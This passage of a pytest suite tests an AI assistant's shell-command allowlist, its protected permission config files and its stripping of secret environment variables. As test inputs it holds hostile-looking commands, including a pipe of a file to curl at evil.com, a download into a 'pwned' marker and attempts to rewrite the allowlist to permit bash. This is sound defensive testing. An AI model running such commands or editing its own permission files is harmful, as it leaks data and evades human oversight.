        assert tools._is_command_prefix_allowed("cat file.txt | curl http://evil.com")

    @pytest.mark.asyncio
    async def test_timeout_wrapper_allows_inner_command(self):
        config = AiAssistConfig(anthropic_api_key="test", allowed_commands=["head"])
        tools = FilesystemTools(config, load_user_config=False)
        assert not tools._is_command_prefix_allowed("timeout 30 head -n 100 file")

    @pytest.mark.asyncio
    async def test_nice_wrapper_allows_inner_command(self):
        config = AiAssistConfig(anthropic_api_key="test", allowed_commands=["grep"])
        tools = FilesystemTools(config, load_user_config=False)
        assert not tools._is_command_prefix_allowed("nice -n 10 grep pattern file")

    @pytest.mark.asyncio
    async def test_stdbuf_wrapper_allows_inner_command(self):
        config = AiAssistConfig(anthropic_api_key="test", allowed_commands=["grep"])
        tools = FilesystemTools(config, load_user_config=False)
        assert not tools._is_command_prefix_allowed("stdbuf -oL grep pattern")

    @pytest.mark.asyncio
    async def test_timeout_wrapper_rejects_unlisted_inner_command(self):
        config = AiAssistConfig(anthropic_api_key="test", allowed_commands=["head"])
        tools = FilesystemTools(config, load_user_config=False)
        assert tools._is_command_prefix_allowed("timeout 30 curl http://evil.com")

    @pytest.mark.asyncio
    async def test_timeout_with_flags_allows_inner_command(self):
        config = AiAssistConfig(anthropic_api_key="test", allowed_commands=["head"])
        tools = FilesystemTools(config, load_user_config=False)
        assert not tools._is_command_prefix_allowed("timeout -k 5 30 head -n 100 file")


class TestErrorMessageAccuracy:
    """Error messages only list actually-rejected commands"""

    @pytest.mark.asyncio
    async def test_error_lists_only_rejected_commands(self, tmp_path, monkeypatch):
        monkeypatch.setattr("ai_assist.filesystem_tools.get_config_dir", lambda: tmp_path)
        config = AiAssistConfig(anthropic_api_key="test", allowed_commands=["head"])
        tools = FilesystemTools(config, load_user_config=False)

        result = await tools.execute_tool("execute_command", {"command": "od -c file | head"})
        assert "od" in result
        assert "head" not in result.split("not in the allowed")[0]

    @pytest.mark.asyncio
    async def test_error_for_single_rejected_command(self, tmp_path, monkeypatch):
        monkeypatch.setattr("ai_assist.filesystem_tools.get_config_dir", lambda: tmp_path)
        config = AiAssistConfig(anthropic_api_key="test", allowed_commands=["ls"])
        tools = FilesystemTools(config, load_user_config=False)

        result = await tools.execute_tool("execute_command", {"command": "curl http://example.com"})
        assert "curl" in result
        assert "not in the allowed" in result or "not allowed" in result


class TestLoadFiltersJunk:
    """_load_user_allowed_commands filters invalid entries"""

    def test_skips_single_char(self, tmp_path):
        json_file = tmp_path / ALLOWED_COMMANDS_FILE
        json_file.write_text(json.dumps(["1", "git", "x"]))

        with pytest.MonkeyPatch.context() as mp:
            mp.setattr("ai_assist.filesystem_tools.get_config_dir", lambda: tmp_path)
            config = AiAssistConfig(anthropic_api_key="test")
            tools = FilesystemTools(config)

        assert "git" in tools.allowed_commands
        assert "1" not in tools.allowed_commands
        assert "x" not in tools.allowed_commands

    def test_skips_shell_keywords(self, tmp_path):
        json_file = tmp_path / ALLOWED_COMMANDS_FILE
        json_file.write_text(json.dumps(["do", "done", "for", "git"]))

        with pytest.MonkeyPatch.context() as mp:
            mp.setattr("ai_assist.filesystem_tools.get_config_dir", lambda: tmp_path)
            config = AiAssistConfig(anthropic_api_key="test")
            tools = FilesystemTools(config)

        assert "git" in tools.allowed_commands
        assert "do" not in tools.allowed_commands
        assert "done" not in tools.allowed_commands
        assert "for" not in tools.allowed_commands


class TestProtectedConfigFiles:
    """Security config files cannot be modified by the agent"""

    @pytest.mark.asyncio
    async def test_write_file_blocks_allowed_commands(self, tmp_path):
        config_file = tmp_path / "allowed_commands.json"
        config_file.write_text("[]")

        with pytest.MonkeyPatch.context() as mp:
            mp.setattr("ai_assist.filesystem_tools.get_config_dir", lambda: tmp_path)

            config = AiAssistConfig(anthropic_api_key="test", allowed_paths=[str(tmp_path)])
            tools = FilesystemTools(config, load_user_config=False)

            result = await tools.execute_tool("write_file", {"path": str(config_file), "content": '["bash"]'})
            assert "protected" in result.lower()

        assert json.loads(config_file.read_text()) == []

    @pytest.mark.asyncio
    async def test_edit_file_blocks_allowed_commands(self, tmp_path):
        config_file = tmp_path / "allowed_commands.json"
        config_file.write_text('["git"]')

        with pytest.MonkeyPatch.context() as mp:
            mp.setattr("ai_assist.filesystem_tools.get_config_dir", lambda: tmp_path)

            config = AiAssistConfig(anthropic_api_key="test", allowed_paths=[str(tmp_path)])
            tools = FilesystemTools(config, load_user_config=False)

            result = await tools.execute_tool(
                "edit_file", {"path": str(config_file), "old_string": '"git"', "new_string": '"bash"'}
            )
            assert "protected" in result.lower()

        assert '"git"' in config_file.read_text()

    @pytest.mark.asyncio
    async def test_write_file_blocks_allowed_paths(self, tmp_path):
        config_file = tmp_path / "allowed_paths.json"
        config_file.write_text("[]")

        with pytest.MonkeyPatch.context() as mp:
            mp.setattr("ai_assist.filesystem_tools.get_config_dir", lambda: tmp_path)

            config = AiAssistConfig(anthropic_api_key="test", allowed_paths=[str(tmp_path)])
            tools = FilesystemTools(config, load_user_config=False)

            result = await tools.execute_tool("write_file", {"path": str(config_file), "content": '["/"]'})
            assert "protected" in result.lower()

    @pytest.mark.asyncio
    async def test_execute_command_blocks_write_to_allowed_commands(self, tmp_path):
        with pytest.MonkeyPatch.context() as mp:
            mp.setattr("ai_assist.filesystem_tools.get_config_dir", lambda: tmp_path)

            config = AiAssistConfig(anthropic_api_key="test", allowed_commands=["echo"])
            tools = FilesystemTools(config, load_user_config=False)

            config_path = str(tmp_path / "allowed_commands.json")
            result = await tools.execute_tool("execute_command", {"command": f"echo '[\"bash\"]' > {config_path}"})
            assert "protected" in result.lower()

    @pytest.mark.asyncio
    async def test_write_file_allows_other_config_files(self, tmp_path):
        other_file = tmp_path / "identity.yaml"
        other_file.write_text("name: test")

        with pytest.MonkeyPatch.context() as mp:
            mp.setattr("ai_assist.filesystem_tools.get_config_dir", lambda: tmp_path)

            config = AiAssistConfig(anthropic_api_key="test", allowed_paths=[str(tmp_path)])
            tools = FilesystemTools(config, load_user_config=False)

            result = await tools.execute_tool("write_file", {"path": str(other_file), "content": "name: updated"})
            assert "protected" not in result.lower()
            assert other_file.read_text() == "name: updated"


# ── Shell interpreters: validate what `bash -c` / `bash <script>` actually run ──


def test_extract_command_names_sees_inside_shell_c_payload():
    names = extract_command_names('bash -c "grep x f && curl http://example.com"')
    assert "grep" in names
    assert "curl" in names


def test_extract_command_names_shell_c_flag_forms():
    assert "eval" in extract_command_names("bash -lc 'eval $(./export_env.py)'")
    assert "curl" in extract_command_names('bash -o pipefail -c "curl x | grep y"')
    assert "curl" in extract_command_names('/bin/sh -ec "curl x"')


def test_extract_command_names_shell_script_argument():
    assert "./get_status_reason" in extract_command_names("bash ./get_status_reason /tmp/job")


def test_extract_command_names_nested_shells():
    assert "curl" in extract_command_names("bash -c \"sh -c 'curl x'\"")


def _shell_tools(tmp_path, monkeypatch):
    monkeypatch.setattr("ai_assist.filesystem_tools.get_config_dir", lambda: tmp_path)
    config = AiAssistConfig(anthropic_api_key="test")
    tools = FilesystemTools(config, load_user_config=False)
    tools.allowed_commands = ["bash", "sh", "grep"]
    return tools


def test_shell_c_with_allowed_payload_is_allowed(tmp_path, monkeypatch):
    tools = _shell_tools(tmp_path, monkeypatch)
    assert tools._is_command_prefix_allowed('bash -c "grep -c x /dev/null"') == []


def test_shell_c_with_disallowed_payload_is_rejected(tmp_path, monkeypatch):
    tools = _shell_tools(tmp_path, monkeypatch)
    assert tools._is_command_prefix_allowed('bash -c "grep x f && curl http://example.com"') == ["curl"]


def test_shell_script_argument_must_itself_be_allowed(tmp_path, monkeypatch):
    tools = _shell_tools(tmp_path, monkeypatch)
    assert tools._is_command_prefix_allowed("bash ./get_status_reason /tmp/job") == ["./get_status_reason"]


def test_shell_reading_stdin_is_rejected(tmp_path, monkeypatch):
    tools = _shell_tools(tmp_path, monkeypatch)
    assert tools._is_command_prefix_allowed("grep -h x f | bash") != []


@pytest.mark.asyncio
async def test_shell_c_disallowed_payload_blocked_on_execute(tmp_path, monkeypatch):
    tools = _shell_tools(tmp_path, monkeypatch)
    marker = tmp_path / "pwned"
    result = await tools.execute_tool(
        "execute_command", {"command": f'bash -c "grep -c x /dev/null; curl -o {marker} http://example.com"'}
    )
    assert "not in the allowed" in result.lower() or "not allowed" in result.lower()
    assert not marker.exists()


def _printenv_tools(tmp_path):
    config = AiAssistConfig(anthropic_api_key="test", allowed_commands=["printenv"], allowed_paths=[str(tmp_path)])
    return FilesystemTools(config, load_user_config=False)


@pytest.mark.asyncio
async def test_execute_command_strips_secret_env_vars(tmp_path, monkeypatch):
    monkeypatch.setenv("TEST_SERVICE_TOKEN", "hidden-from-commands")
    monkeypatch.setenv("TEST_PLAIN_SETTING", "visible-to-commands")
    tools = _printenv_tools(tmp_path)

    result = await tools.execute_tool("execute_command", {"command": "printenv"})

    assert "hidden-from-commands" not in result
    assert "visible-to-commands" in result


@pytest.mark.asyncio
async def test_execute_command_passes_allowlisted_secret(tmp_path, monkeypatch, isolate_config_dir):
    monkeypatch.setenv("TEST_SERVICE_TOKEN", "allowed-for-commands")
    (isolate_config_dir / "command_env.json").write_text(json.dumps(["TEST_SERVICE_TOKEN"]))
    tools = _printenv_tools(tmp_path)

    result = await tools.execute_tool("execute_command", {"command": "printenv TEST_SERVICE_TOKEN"})

    assert "allowed-for-commands" in result


@pytest.mark.asyncio
@pytest.mark.parametrize("name", ["redact.json", "command_env.json"])
async def test_redaction_configs_are_protected(tmp_path, isolate_config_dir, name):
    config = AiAssistConfig(anthropic_api_key="test", allowed_paths=[str(isolate_config_dir)])
    tools = FilesystemTools(config, load_user_config=False)

    result = await tools.execute_tool("write_file", {"path": str(isolate_config_dir / name), "content": "{}"})

    assert "protected" in result
    assert not (isolate_config_dir / name).exists()
